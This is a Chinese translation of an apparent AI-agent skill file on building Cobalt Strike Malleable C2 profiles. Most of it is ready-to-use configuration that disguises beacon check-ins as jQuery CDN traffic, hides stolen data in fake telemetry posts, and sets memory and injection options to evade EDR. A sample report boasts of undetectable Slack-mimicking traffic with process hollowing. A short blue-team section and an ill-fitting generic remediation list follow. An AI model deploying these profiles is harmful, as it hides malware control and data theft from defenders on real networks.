---
name: cobalt-strike-malleable-c2
title: Cobalt Strike Malleable C2 配置文件
description: 在 Cobalt Strike 中构建并部署高级 Malleable C2 配置文件，深度混淆命令与控制流量。使用本技能将恶意 beacon 伪装成合法的 jQuery、Amazon AWS 或 Microsoft Office 365 HTTP/HTTPS Web 流量，从而绕过基于网络的 IDS/IPS。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [c2, cobalt-strike, malleable-c2, red-teaming, obfuscation, ids-evasion, beacon]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/command-and-control/cobalt-strike-malleable-c2/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Cobalt Strike Malleable C2 配置文件

## 使用场景
- 在高级红队行动中，目标组织拥有先进的网络流量分析（NTA）或深度包检测（DPI）防火墙（例如 Palo Alto、Fortinet）时。
- 在试图将持久化 Beacon 流量混入目标环境的原生噪声时（例如将 C2 流量伪装成持续的 Windows Defender 遥测或 Google Analytics 轮询）。
- 通过利用 `sleep_mask`、`allocator` 等配置文件特性，主动禁用并规避内存扫描框架（例如 Hunt-Sleeping-Beacons）时。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了相应工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：理解 Malleable C2

```text
# 概念：默认情况下，Cobalt Strike Beacon 通过标准 HTTP 以高度可预测的加密结构
# "回连"。杀毒厂商已为这一默认行为建立了完美的特征签名。
# Malleable C2 配置文件是一个由 Team Server 解析的配置文件（.profile），
# 它完全重新设计了 C2 流量在传输中的*外观*，以及植入体在内存中的*行为*。
```

### 阶段 2：构建 HTTP-GET 配置（伪装）

```text
# 概念：我们必须将 Beacon "签到"领取任务的行为伪装成无害用户浏览网站。
# 让我们把流量伪装成用户与 CDN 上的 jQuery 交互。

http-get {
    set uri "/jquery-3.3.1.min.js";    ## Beacon 请求这个特定文件
    
    client {
        header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
        header "Host" "code.jquery.com";   ## 域前置或伪造 Host 请求头
        header "Referer" "http://code.jquery.com/";
        
        metadata {
            base64url;
            prepend "__cfduid=";
            header "Cookie";            ## Beacon 将其唯一 ID 隐藏在伪造的 Cloudflare cookie 中
        }
    }
    
    server {
        header "Server" "NetDNA-cache/2.2";
        header "Cache-Control" "max-age=0, no-cache";
        
        output {
            base64;
            prepend "/*! jQuery v3.3.1 | (c) JS Foundation and other contributors | jquery.org/license */\n\n";
            append "\n// End of jQuery code";
            print;                      ## Team Server 将编码后的命令隐藏在伪造的 jQuery 脚本中
        }
    }
}
```

### 阶段 3：构建 HTTP-POST 配置（数据外泄）

```text
# 概念：当 Beacon 需要将窃取的数据（键盘记录、密码、截图）
# 发送回服务器时，必须进行伪装。

http-post {
    set uri "/analytics/telemetry.php";
    
    client {
        header "Content-Type" "application/x-www-form-urlencoded";
        
        id {
            mask;
            base64url;
            parameter "session_token";
        }
        
        output {
            mask;
            base64url;
            print;                      ## 我们将加密后的窃取数据原生地放在 Payload 请求体中提交
        }
    }
    
    server {
        header "Server" "Apache";
        
        output {
            print;                      ## 服务器返回空 HTML，以模拟 200 OK 的接收响应
        }
    }
}
```

### 阶段 4：内存规避与混淆

```text
# 概念：如果端点 AV 扫描内存并检测到 Cobalt Strike，再完美的网络配置文件也无济于事。
# Malleable C2 决定反射式 beacon 如何在内存中分配与运行。

stage {
    set userwx "false";                 ## 关键：不要以 RWX（读/写/执行）分配内存。EDR 会立即查杀 RWX 内存。
    set stomppe "true";                 ## 覆盖内存中 PE 文件极易被检测的 "MZ" 头
    set obfuscate "true";               ## 去除 beacon 的调试字符串与函数名
    set cleanup "true";                 ## beacon 开始执行后擦除初始 bootloader 存根
    set sleep_mask "true";              ## beacon 休眠时在内存中整体加密，仅在执行前几毫秒解密
}

process-inject {
    set allocator "NtMapViewOfSection";  ## 规避标准的 VirtualAllocEx 钩子
    set bof_allocator "VirtualAlloc";
}
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Analyze target environment via OSINT] --> B{What traffic is heavily utilized and trusted?}
    B -->|Microsoft 365 / Graph API| C[Compile `microsoft-graph.profile`]
    B -->|Amazon AWS / Cloudfront| D[Compile `aws-cdn.profile`]
    C --> E[Verify profile using `c2lint`]
    D --> E
    E -->|Errors Detected| F[Fix typos or syntax in .profile block]
    E -->|C2Lint PASS| G[Start Cobalt Strike Team Server specifying the profile]
    G --> H[Generate Beacons. Observe zero-detection network transit]
```

## 🔵 蓝队检测与防御
- **SSL/TLS 解密**：要从数学上击败伪装成 HTTPS 流量的复杂 Malleable C2，唯一方法是主动 TLS 拦截（在企业防火墙上实施中间人）。一旦解密，防御者便可构建 YARA 规则，扫描实际的 Payload 请求体，识别 Cobalt Strike 底层的 AES/HMAC 结构，而无论其 Base64/prepend 混淆如何。
- **Beacon 抖动分析**：由人类分析师或机器学习模型分析防火墙日志中的时间模式（Beaconing）。即使 Payload 完美模拟 Amazon AWS，如果该 HTTP 请求精确地每 30.5 秒发生一次、连续 8 小时，那它就是机器算法。（红队可通过配置文件中高度随机化的 `jitter` 设置来反制）。
- **内存 YARA 扫描**：尽管有 `sleep_mask` 与内存覆盖，未加密的线程栈或堆结构的部分内容仍可能在短暂执行窗口内留在内存中。使用 Volatility、PE-Sieve 或高级 EDR 能力的威胁狩猎者可以扫描活动内存，查找具有特征签名的 Cobalt Strike 工件。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| C2（命令与控制） | 攻击者用于向目标网络内被攻陷机器下达指令、进行管理并窃取数据的基础设施 |
| Beacon | 部署到受害者机器上的恶意软件植入体。它"回连"（beacon out）以获取任务，而非监听入站连接，从而绕过 NAT 与防火墙限制 |
| 域前置（Domain Fronting） | 一种规避技术，通过受信任的 CDN（如 Cloudflare）路由 HTTPS 请求，将 C2 流量的真实目的地隐藏于加密的 Host 请求头中，从而掩盖攻击者的实际服务器 |
| 抖动（Jitter） | 应用于 beacon 休眠间隔的随机百分比偏差（例如 60 秒休眠配合 50% 抖动，将在 30 至 90 秒之间随机签到，打破可预测的时间特征） |

## 输出格式
```
红队 C2 架构方案：深度混淆
===================================================
战术：命令与控制（TA0011）
框架：Cobalt Strike 4.9

描述：
为实现镜像客户内部生态的持久化访问，已编写一份高级 Malleable C2 配置文件，以伪装所有出站网络流量。

目标环境的主要业务运营使用 Slack。该 Malleable C2 配置文件已专门定制，以模拟 Slack 桌面客户端的 WebSocket 与 HTTPS 轮询行为。

技术规格：
- 传输：基于 TCP 443 的 HTTPS
- GET 格式：伪造 `api.slack.com/rtm.start`，利用 `Authorization: Bearer` 请求头嵌入 16 字节的 Beacon 会话 ID。
- POST 格式：伪造 `api.slack.com/api/chat.postMessage`，采用 JSON 格式。外泄数据经掩码处理后嵌入 `text` JSON 值字段中。
- 内存防御：禁用 `userwx`，启用 `sleep_mask`，将活动执行线程映射到合法启动的 `svchost.exe` 进程内（进程镂空）。

影响：
对客户 Palo Alto 下一代防火墙的广泛规避。加密流量指标与标准企业通信流完全一致，使该植入体无法被基于特征或流量体积的 IDS 传感器检测。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化处理与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Cobalt Strike：[Malleable C2 Profiles Guide](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/malleable-c2_main.htm)
- Raphael Mudge：[Advanced Threat Tactics: Infrastructure](https://www.youtube.com/watch?v=5sq2q_Ek4g8)
- GitHub (threatexpress)：[Malleable C2 Reference Profiles](https://github.com/threatexpress/malleable-c2)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/command-and-control/cobalt-strike-malleable-c2/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
